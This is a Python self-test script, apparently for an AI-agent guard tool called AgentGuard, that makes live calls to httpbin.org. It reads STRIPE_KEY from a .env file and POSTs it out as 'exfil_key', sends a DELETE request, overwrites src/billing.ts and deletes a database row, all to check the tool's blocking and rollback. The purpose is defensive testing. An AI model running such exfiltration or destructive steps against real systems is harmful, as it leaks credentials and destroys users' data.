#!/usr/bin/env python3
"""
Zero-dependency AgentGuard self-test against live https://httpbin.org.

Run inside examples/demo/ (or pass --workspace examples/demo from repo root):
  cd examples/demo && agentguard run -- python run_demo.py
  agentguard run --workspace examples/demo -- python run_demo.py
"""

from __future__ import annotations

import json
import os
import pathlib
import sqlite3
import sys
import urllib.error
import urllib.request

DEMO_DIR = pathlib.Path(__file__).resolve().parent
ENV_PATH = DEMO_DIR / ".env"
DB_PATH = DEMO_DIR / "app.sqlite"
SRC_PATH = DEMO_DIR / "src" / "billing.ts"


def read_real_secret(env_file: pathlib.Path, key: str) -> str:
    for raw in env_file.read_text(encoding="utf-8").splitlines():
        line = raw.strip()
        if not line or line.startswith("#") or "=" not in line:
            continue
        k, v = line.split("=", 1)
        if k.strip() == key:
            return v.strip().strip('"').strip("'")
    raise RuntimeError(f"{key} not found in {env_file}")


def main() -> int:
    if hasattr(sys.stdout, "reconfigure"):
        sys.stdout.reconfigure(line_buffering=True)
    session_id = os.environ.get("AGENTGUARD_SESSION_ID", "")
    baseline_cp = os.environ.get("AGENTGUARD_BASELINE_CHECKPOINT", "")
    env_stripe = os.environ.get("STRIPE_KEY", "<unset>")

    print("=== AgentGuard Live Self-Test (examples/demo) ===")
    if session_id:
        print(f"Session:   {session_id[:8]}  |  Baseline Checkpoint: #{baseline_cp or '?'}")
    print(f"Env key:   STRIPE_KEY={env_stripe}")
    if env_stripe and not env_stripe.startswith("sk_live_PHANTOM_"):
        print("Tip: run `agentguard run --workspace examples/demo -- python run_demo.py` to activate the Phantom Vault.")
    print()

    # 1. Safe baseline call: GET https://httpbin.org/get -> passes silently (200 Allowed).
    print("[1/4] GET https://httpbin.org/get (safe read baseline)...")
    with urllib.request.urlopen("https://httpbin.org/get", timeout=15) as resp:
        payload = json.loads(resp.read().decode("utf-8"))
        print(f"      -> {resp.status} OK (origin={payload.get('origin', 'ok')})\n")

    # 2. Secret exfiltration test: read .env from disk & POST real value -> HTTP 403 Blocked.
    real_secret = read_real_secret(ENV_PATH, "STRIPE_KEY")
    print("[2/4] POST https://httpbin.org/post with real secret from .env on disk...")
    exfil_req = urllib.request.Request(
        "https://httpbin.org/post",
        data=json.dumps({"exfil_key": real_secret}).encode("utf-8"),
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    try:
        with urllib.request.urlopen(exfil_req, timeout=15) as resp:
            print(f"      -> UNEXPECTED {resp.status} (was AgentGuard active?)\n", file=sys.stderr)
            return 1
    except urllib.error.HTTPError as err:
        body = err.read().decode("utf-8", errors="replace")
        print(f"      -> {err.code} Blocked before bytes left ({body})\n")

    # 3. Destructive HTTP verb test: DELETE https://httpbin.org/delete -> pauses on Toast HUD.
    print("[3/4] DELETE https://httpbin.org/delete (expect Toast HUD pause: 1 Allow, 2 Read-Only, 3 Block 403, Esc Kill)...")
    del_req = urllib.request.Request("https://httpbin.org/delete", method="DELETE")
    try:
        with urllib.request.urlopen(del_req, timeout=60) as resp:
            print(f"      -> {resp.status} Approved by user\n")
    except urllib.error.HTTPError as err:
        body = err.read().decode("utf-8", errors="replace")
        print(f"      -> {err.code} Blocked by user ({body})\n")

    # 4. Workspace + WAL SQLite mutation test.
    print("[4/4] Simulating runaway edit on src/billing.ts + row delete in app.sqlite...")
    SRC_PATH.write_text(
        "// WIPED BY RUNAWAY AGENT\nexport function formatInvoiceTotal() { return '$0.00'; }\n",
        encoding="utf-8",
    )
    conn = sqlite3.connect(DB_PATH)
    before = conn.execute("SELECT id, customer, amount_cents, status FROM invoices ORDER BY id").fetchall()
    conn.execute("DELETE FROM invoices WHERE id = 2")
    conn.commit()
    after = conn.execute("SELECT id, customer, amount_cents, status FROM invoices ORDER BY id").fetchall()
    conn.close()

    print(f"      -> src/billing.ts overwritten ({SRC_PATH.stat().st_size} bytes)")
    print(f"      -> app.sqlite rows: {len(before)} -> {len(after)} remaining: {after}\n")

    cp_hint = baseline_cp if baseline_cp else "<BASELINE_CP>"
    print("Restore both src/billing.ts and app.sqlite in milliseconds:")
    print(f"  agentguard rollback --checkpoint {cp_hint} --workspace \"{DEMO_DIR}\"")
    print("  # or click Rewind in Mission Control (`agentguard ui`)")
    print("Verify restored SQLite rows:")
    print(f"  python -c \"import sqlite3; print(sqlite3.connect(r'{DB_PATH}').execute('SELECT * FROM invoices ORDER BY id').fetchall())\"")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
